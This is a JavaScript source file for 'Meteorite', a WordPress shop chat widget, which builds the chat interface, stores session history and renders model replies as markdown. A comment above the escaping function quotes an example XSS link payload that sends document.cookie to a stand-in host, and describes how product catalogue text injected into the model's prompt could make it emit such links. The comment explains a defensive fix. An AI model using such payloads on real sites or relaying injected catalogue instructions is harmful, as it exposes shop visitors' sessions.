(function() {
'use strict';

const _cfg = (typeof mtrtConfig !== 'undefined') ? mtrtConfig : {};
const CONFIG = {
  // Endpoints REST de este mismo WordPress. El widget no conoce ni la URL del
  // backend ni la API key: las pone PHP al reenviar (ver mtrt_widget_proxy en
  // shop-chat-ai.php). Mismo origen, así que tampoco hay CORS ni preflight.
  restUrl: (_cfg.restUrl || '/wp-json/shop-chat-ai/v1').replace(/\/$/, ''),
  // Carpeta con las fuentes empaquetadas en el plugin. Nada se carga de Google
  // Fonts ni de ningún CDN: las normas de WordPress.org y el RGPD lo exigen.
  fontsUrl: (_cfg.fontsUrl || '').replace(/\/$/, ''),
  // El enlace "Powered by" es opt-in (apagado por defecto): lo activa el
  // administrador de la tienda en los ajustes del plugin.
  showBranding: _cfg.showBranding === true,
};

const FONT_FACES = CONFIG.fontsUrl ? [
  ['DM Sans', 300, 'dm-sans-latin-300-normal.woff2'],
  ['DM Sans', 400, 'dm-sans-latin-400-normal.woff2'],
  ['DM Sans', 500, 'dm-sans-latin-500-normal.woff2'],
  ['DM Serif Display', 400, 'dm-serif-display-latin-400-normal.woff2'],
].map(([family, weight, file]) =>
  "@font-face{font-family:'" + family + "';font-style:normal;font-weight:" + weight +
  ";font-display:swap;src:url('" + CONFIG.fontsUrl + '/' + file + "') format('woff2');}"
).join('') : '';

const MAX_HISTORY = 12; // mensajes (6 turnos completos)

class ShopWidget {
  constructor() {
    this.open = false;
    this.history = this._loadHistory();
    this.mount();
    this.bind();
    if (this.history.length > 0) this._renderHistory();
  }

  // ── Historial ──────────────────────────────────────────────────────────────

  _loadHistory() {
    try {
      return JSON.parse(sessionStorage.getItem('mtrt_history') || '[]');
    } catch (e) {
      return [];
    }
  }

  _saveHistory() {
    try {
      sessionStorage.setItem('mtrt_history', JSON.stringify(this.history));
    } catch (e) {}
  }

  _pushHistory(role, content) {
    this.history.push({ role, content });
    if (this.history.length > MAX_HISTORY) {
      this.history = this.history.slice(-MAX_HISTORY);
    }
    this._saveHistory();
  }

  _renderHistory() {
    this.history.forEach(({ role, content }) => {
      this.addMessage(content, role === 'user' ? 'user' : 'bot');
    });
  }

  mount() {
    const style = document.createElement('style');
    style.textContent = `
      ${FONT_FACES}
      .mtrt-container {
        position:fixed!important;
        right:28px!important;
        bottom:28px!important;
        z-index:2147483647!important;
        display:flex!important;
        flex-direction:column!important;
        align-items:flex-end!important;
        font-family:'DM Sans',-apple-system,BlinkMacSystemFont,sans-serif!important;
      }
      .mtrt-widget {
        width:376px!important;
        max-width:calc(100vw - 32px)!important;
        height:600px!important;
        max-height:calc(100vh - 120px)!important;
        margin-bottom:14px!important;
        background:#ffffff!important;
        border-radius:20px!important;
        overflow:hidden!important;
        border:1px solid rgba(0,0,0,0.08)!important;
        box-shadow:0 2px 8px rgba(0,0,0,0.06),0 16px 40px rgba(0,0,0,0.10),0 48px 96px rgba(0,0,0,0.28)!important;
        display:flex!important;
        flex-direction:column!important;
        transform-origin:bottom right!important;
        animation:mtrt-enter 0.32s cubic-bezier(0.22,1,0.36,1) forwards!important;
      }
      @keyframes mtrt-enter{from{opacity:0;transform:scale(0.9) translateY(16px)}to{opacity:1;transform:scale(1) translateY(0)}}
      .mtrt-hidden{display:none!important;}
      .mtrt-messages {
        flex:1!important;
        overflow-y:auto!important;
        overflow-x:hidden!important;
        padding:20px 18px!important;
        display:flex!important;
        flex-direction:column!important;
        gap:10px!important;
        background:#f7f7f8!important;
        scroll-behavior:smooth!important;
      }
      .mtrt-messages::-webkit-scrollbar{width:4px!important;}
      .mtrt-messages::-webkit-scrollbar-thumb{background:rgba(0,0,0,0.12)!important;border-radius:999px!important;}
      .mtrt-msg {
        max-width:80%!important;
        padding:11px 15px!important;
        border-radius:16px!important;
        font-size:13.5px!important;
        line-height:1.55!important;
        white-space:pre-wrap!important;
        word-break:break-word!important;
        animation:mtrt-msg-in 0.22s cubic-bezier(0.22,1,0.36,1) forwards!important;
      }
      @keyframes mtrt-msg-in{from{opacity:0;transform:translateY(6px)}to{opacity:1;transform:translateY(0)}}
      .mtrt-bot {
        background:#ffffff!important;
        color:#111111!important;
        border-top-left-radius:4px!important;
        border:1px solid rgba(0,0,0,0.08)!important;
        box-shadow:0 1px 4px rgba(0,0,0,0.06)!important;
        align-self:flex-start!important;
        font-weight:300!important;
      }
      .mtrt-user {
        align-self:flex-end!important;
        background:#1a1a1a!important;
        color:#ffffff!important;
        border-top-right-radius:4px!important;
        font-weight:400!important;
      }
      .mtrt-typing {
        display:flex!important;
        align-items:center!important;
        gap:4px!important;
        padding:12px 15px!important;
        background:#ffffff!important;
        border:1px solid rgba(0,0,0,0.08)!important;
        border-radius:16px!important;
        border-top-left-radius:4px!important;
        align-self:flex-start!important;
        box-shadow:0 1px 4px rgba(0,0,0,0.06)!important;
        animation:mtrt-msg-in 0.22s cubic-bezier(0.22,1,0.36,1) forwards!important;
      }
      .mtrt-dot {
        width:5px!important;
        height:5px!important;
        border-radius:50%!important;
        background:#a0a0a0!important;
        animation:mtrt-bounce 1.2s infinite ease-in-out!important;
      }
      .mtrt-dot:nth-child(2){animation-delay:0.15s!important;}.mtrt-dot:nth-child(3){animation-delay:0.3s!important;}
      @keyframes mtrt-bounce{0%,60%,100%{transform:translateY(0)}30%{transform:translateY(-4px)}}
      .mtrt-date-label {
        align-self:center!important;
        font-size:11px!important;
        color:#a0a0a0!important;
        letter-spacing:0.06em!important;
        text-transform:uppercase!important;
        padding:4px 0 8px!important;
      }
      .mtrt-input {
        flex:1!important;
        border:1px solid rgba(0,0,0,0.10)!important;
        border-radius:999px!important;
        padding:10px 16px!important;
        outline:none!important;
        font-size:13.5px!important;
        font-family:'DM Sans',sans-serif!important;
        font-weight:300!important;
        color:#111111!important;
        background:#f7f7f8!important;
        transition:border-color 0.18s,box-shadow 0.18s,background 0.18s!important;
        line-height:1.4!important;
      }
      .mtrt-input::placeholder{color:#a0a0a0!important;}
      .mtrt-input:focus{border-color:rgba(0,0,0,0.22)!important;background:#ffffff!important;box-shadow:0 0 0 3px rgba(0,0,0,0.05)!important;}
      .mtrt-branding-link{color:#6b6b6b!important;text-decoration:none!important;font-weight:500!important;transition:color 0.15s!important;}
      .mtrt-branding-link:hover{color:#111111!important;}
      @media(max-width:480px){.mtrt-container{right:16px!important;bottom:16px!important;}.mtrt-widget{width:calc(100vw - 32px)!important;height:calc(100dvh - 110px)!important;}}
    `;
    document.head.appendChild(style);

    const wrap = document.createElement('div');
    wrap.className = 'mtrt-container';

    const branding = CONFIG.showBranding ? `
        <div style="
            display:flex;
            align-items:center;
            justify-content:center;
            gap:4px;
            padding:7px 0 9px;
            font-size:10.5px;
            color:#a0a0a0;
            letter-spacing:0.03em;
            background:#ffffff;
            border-top:1px solid rgba(0,0,0,0.08);
            flex-shrink:0;
            font-family:'DM Sans',sans-serif;
          ">
          Powered by <a href="https://spacexplorer.ai" target="_blank" rel="noopener" class="mtrt-branding-link" style="
              font-size:10.5px!important;
              color:#6b6b6b!important;
              text-decoration:none!important;
              font-weight:500!important;
              font-family:'DM Sans',sans-serif!important;
            ">spacexplorer.ai</a>
        </div>
    ` : '';

    wrap.innerHTML = `
      <div id="mtrtWidget" class="mtrt-widget mtrt-hidden" hidden aria-hidden="true" role="dialog" aria-label="Chat de asistencia">

        <div style="padding:18px 20px;border-bottom:1px solid rgba(0,0,0,0.08);display:flex;align-items:center;gap:14px;background:#ffffff;flex-shrink:0;">
          <div style="width:38px;height:38px;border-radius:50%;background:#f7f7f8;border:1px solid rgba(0,0,0,0.08);display:flex;align-items:center;justify-content:center;flex-shrink:0;">
            <svg width="18" height="18" viewBox="0 0 18 18" fill="none" xmlns="http://www.w3.org/2000/svg" style="display:block;">
              <path d="M16 11.5a1.5 1.5 0 0 1-1.5 1.5H5L2 16V3.5A1.5 1.5 0 0 1 3.5 2h11A1.5 1.5 0 0 1 16 3.5z" stroke="#6b6b6b" stroke-width="1.4" stroke-linecap="round" stroke-linejoin="round"/>
            </svg>
          </div>
          <div style="flex:1;display:flex;flex-direction:column;gap:3px;">
            <span style="font-family:'DM Serif Display',Georgia,serif;font-size:15px;font-weight:400;color:#111111;letter-spacing:-0.01em;line-height:1.2;">Meteorite</span>
            <span style="display:flex;align-items:center;gap:5px;font-size:11.5px;color:#a0a0a0;font-weight:300;">
              <span style="width:6px;height:6px;border-radius:50%;background:#3ecf8e;flex-shrink:0;box-shadow:0 0 0 2px rgba(62,207,142,0.2);display:inline-block;"></span>
              En línea &middot; responde al instante
            </span>
          </div>
          <button id="mtrtClose" type="button" aria-label="Cerrar chat" style="
              width:32px;
              height:32px;
              border:none;
              border-radius:50%;
              background:transparent;
              cursor:pointer;
              display:flex;
              align-items:center;
              justify-content:center;
              flex-shrink:0;
              padding:0;
              color:#a0a0a0;
              transition:background 0.15s,color 0.15s;
            " onmouseover="this.style.background='#f7f7f8';this.style.color='#111111'" onmouseout="this.style.background='transparent';this.style.color='#a0a0a0'">
            <svg width="14" height="14" viewBox="0 0 14 14" fill="none" xmlns="http://www.w3.org/2000/svg" style="display:block;pointer-events:none;">
              <line x1="1" y1="1" x2="13" y2="13" stroke="currentColor" stroke-width="1.8" stroke-linecap="round"/>
              <line x1="13" y1="1" x2="1" y2="13" stroke="currentColor" stroke-width="1.8" stroke-linecap="round"/>
            </svg>
          </button>
        </div>

        <div id="mtrtMessages" class="mtrt-messages">
          <span class="mtrt-date-label">Hoy</span>
          <div class="mtrt-msg mtrt-bot">¡Hola! Soy Meteorite, tu asistente virtual. Estoy aquí para ayudarte a encontrar lo que necesitas. ¿En qué puedo ayudarte?</div>
        </div>

        <div style="display:flex;align-items:center;gap:8px;padding:14px 16px;background:#ffffff;border-top:1px solid rgba(0,0,0,0.08);flex-shrink:0;">
          <input id="mtrtInput" class="mtrt-input" type="text" placeholder="Escribe tu consulta…" autocomplete="off" spellcheck="false" aria-label="Mensaje"/>
          <button id="mtrtSend" type="button" aria-label="Enviar mensaje" style="
              width:40px;
              height:40px;
              min-width:40px;
              border:none;
              border-radius:50%;
              background:#1a1a1a;
              color:#ffffff;
              cursor:pointer;
              display:flex;
              align-items:center;
              justify-content:center;
              flex-shrink:0;
              padding:0;
              box-shadow:0 4px 14px rgba(0,0,0,0.18);
              transition:transform 0.18s,box-shadow 0.18s;
            " onmouseover="this.style.transform='scale(1.08)';this.style.boxShadow='0 6px 20px rgba(0,0,0,0.24)'" onmouseout="this.style.transform='scale(1)';this.style.boxShadow='0 4px 14px rgba(0,0,0,0.18)'">
            <svg width="16" height="16" viewBox="0 0 16 16" fill="none" xmlns="http://www.w3.org/2000/svg" style="display:block;pointer-events:none;">
              <path d="M14.5 1.5L8 8M14.5 1.5L10 14.5L8 8M14.5 1.5L1.5 6L8 8" stroke="#ffffff" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"/>
            </svg>
          </button>
        </div>

        ${branding}
      </div>

      <button id="mtrtToggle" type="button" aria-label="Abrir chat de asistencia" aria-expanded="false" style="
          width:56px;
          height:56px;
          border:none;
          border-radius:50%;
          background:#ffffff;
          color:#1a1a1a;
          cursor:pointer;
          display:flex;
          align-items:center;
          justify-content:center;
          flex-shrink:0;
          padding:0;
          box-shadow:0 2px 8px rgba(0,0,0,0.06),0 8px 24px rgba(0,0,0,0.10),0 24px 48px rgba(0,0,0,0.18),0 0 0 1px rgba(0,0,0,0.08);
          transition:transform 0.22s cubic-bezier(0.34,1.56,0.64,1),box-shadow 0.22s;
        " onmouseover="this.style.transform='scale(1.07) translateY(-2px)'" onmouseout="this.style.transform='scale(1) translateY(0)'">
        <svg width="24" height="24" viewBox="0 0 24 24" fill="none" xmlns="http://www.w3.org/2000/svg" style="display:block;pointer-events:none;">
          <path d="M21 15a2 2 0 0 1-2 2H7l-4 4V5a2 2 0 0 1 2-2h14a2 2 0 0 1 2 2z" stroke="#1a1a1a" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"/>
        </svg>
      </button>
    `;

    document.body.appendChild(wrap);
    this.widget    = document.getElementById('mtrtWidget');
    this.toggleBtn = document.getElementById('mtrtToggle');
    this.closeBtn  = document.getElementById('mtrtClose');
    this.sendBtn   = document.getElementById('mtrtSend');
    this.input     = document.getElementById('mtrtInput');
    this.messages  = document.getElementById('mtrtMessages');
  }

  bind() {
    this.toggleBtn.addEventListener('click', () => this.openWidget());
    this.closeBtn.addEventListener('click', () => this.closeWidget());
    this.sendBtn.addEventListener('click', () => this.send());
    this.input.addEventListener('keydown', (e) => { if (e.key === 'Enter' && !e.shiftKey) this.send(); });
    this.messages.addEventListener('click', (e) => this.trackLinkClick(e));
  }

  // Registra el clic en un enlace de producto recomendado por el bot, para
  // el dashboard de uso del portal de cliente. No bloquea la navegación
  // (el enlace abre en pestaña nueva) ni su resultado.
  trackLinkClick(e) {
    const a = e.target.closest('a');
    if (!a) return;
    fetch(CONFIG.restUrl + '/click', {
      method: 'POST',
      keepalive: true,
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: a.href, text: a.textContent }),
    }).catch(() => {});
  }

  openWidget() {
    this.open = true;
    this.widget.hidden = false;
    this.widget.classList.remove('mtrt-hidden');
    this.widget.setAttribute('aria-hidden', 'false');
    this.toggleBtn.setAttribute('aria-expanded', 'true');
    this.toggleBtn.classList.add('mtrt-hidden');
    setTimeout(() => this.input.focus(), 80);
  }

  closeWidget() {
    this.open = false;
    this.widget.hidden = true;
    this.widget.classList.add('mtrt-hidden');
    this.widget.setAttribute('aria-hidden', 'true');
    this.toggleBtn.setAttribute('aria-expanded', 'false');
    this.toggleBtn.classList.remove('mtrt-hidden');
  }

  showTyping() {
    const el = document.createElement('div');
    el.className = 'mtrt-typing'; el.id = 'mtrtTyping';
    el.innerHTML = '<span class="mtrt-dot"></span><span class="mtrt-dot"></span><span class="mtrt-dot"></span>';
    this.messages.appendChild(el);
    this.messages.scrollTop = this.messages.scrollHeight;
  }

  removeTyping() {
    const el = document.getElementById('mtrtTyping');
    if (el) el.remove();
  }

  async send() {
    const msg = (this.input.value || '').trim();
    if (!msg) return;
    this.addMessage(msg, 'user');
    this.input.value = '';
    this.sendBtn.disabled = true;
    this.showTyping();

    // Snapshot del historial ANTES de añadir el turno actual
    const historySnapshot = [...this.history];

    try {
      const res = await fetch(CONFIG.restUrl + '/chat', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({
          message: msg,
          conversation_history: historySnapshot,
        })
      });
      const data = await res.json().catch(() => ({}));
      this.removeTyping();

      if (!res.ok) {
        // El backend explica el motivo en `detail` (suscripción cancelada,
        // pago pendiente...), pero eso es cosa del dueño de la tienda, no del
        // visitante que está preguntando: a él se le da un mensaje neutro y el
        // detalle se deja en la consola.
        console.warn('ShopWidget: el backend respondió ' + res.status, data.detail || '');
        this.addMessage(
          res.status === 429
            ? 'Estamos atendiendo muchas consultas ahora mismo. Prueba de nuevo en un momento.'
            : 'El asistente no está disponible en este momento.',
          'bot'
        );
        return;
      }

      const respuesta = data.respuesta || 'En este momento no puedo responder. Inténtalo de nuevo.';
      this.addMessage(respuesta, 'bot');

      this._pushHistory('user', msg);
      this._pushHistory('assistant', respuesta);
    } catch (e) {
      this.removeTyping();
      this.addMessage('Error de conexión. Por favor, inténtalo de nuevo.', 'bot');
    } finally {
      this.sendBtn.disabled = false;
      this.input.focus();
    }
  }

  // Las comillas importan tanto como los angulares: parseMarkdown() interpola
  // la URL capturada DENTRO de un atributo (href="..."), así que sin escaparlas
  // basta un enlace tipo
  //   [Ver oferta](https://tienda.com/x" onmouseover="fetch`//evil/`+document.cookie)
  // para cerrar el href e inyectar un manejador de evento que se ejecuta en el
  // dominio de la tienda. Llega hasta aquí por dos caminos: el visitante puede
  // pedirle al LLM que lo escriba (self-XSS), y —lo que de verdad importa— el
  // nombre o la descripción de un producto del catálogo acaban en el prompt y
  // el modelo los reproduce como enlace, con lo que alcanza a cualquier
  // visitante que pregunte por ese producto.
  //
  // M8 (006) blindó el prompt para que el modelo no OBEDEZCA al catálogo; esto
  // blinda el renderizado para que el navegador no obedezca lo que el modelo
  // devuelve. Ver V-B en dev-meta-plugin-sx/planes/006b-segunda-auditoria-seguridad.md.
  esc(s) {
    return String(s)
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;')
      .replace(/'/g, '&#39;');
  }

  // Parsea markdown [texto](url) y URLs crudas
  parseMarkdown(t) {
    return this.esc(t)
      // Negrita **texto**
      .replace(/\*\*([^*]+)\*\*/g, '<strong>$1</strong>')
      // Links markdown [texto](url)
      .replace(/\[([^\]]+)\]\((https?:\/\/[^)]+)\)/g,
        '<a href="$2" target="_blank" rel="noopener noreferrer">$1</a>')
      // URLs crudas (que no vengan ya dentro de un href)
      .replace(/(?<!href=")(https?:\/\/[^\s<>"]+)/g,
        '<a href="$1" target="_blank" rel="noopener noreferrer">$1</a>')
      // Saltos de línea
      .replace(/\n/g, '<br>');
  }

  addMessage(text, type) {
    const div = document.createElement('div');
    const isUser = type === 'user';
    div.className = 'mtrt-msg ' + (isUser ? 'mtrt-user' : 'mtrt-bot');
    if (isUser) {
      div.textContent = text;
    } else {
      div.innerHTML = this.parseMarkdown(text);
    }
    this.messages.appendChild(div);
    this.messages.scrollTop = this.messages.scrollHeight;
  }
}

if (document.readyState === 'loading') {
  document.addEventListener('DOMContentLoaded', init);
} else { init(); }

function init() {
  try { new ShopWidget(); }
  catch (e) { console.error('ShopWidget error:', e); }
}

})();
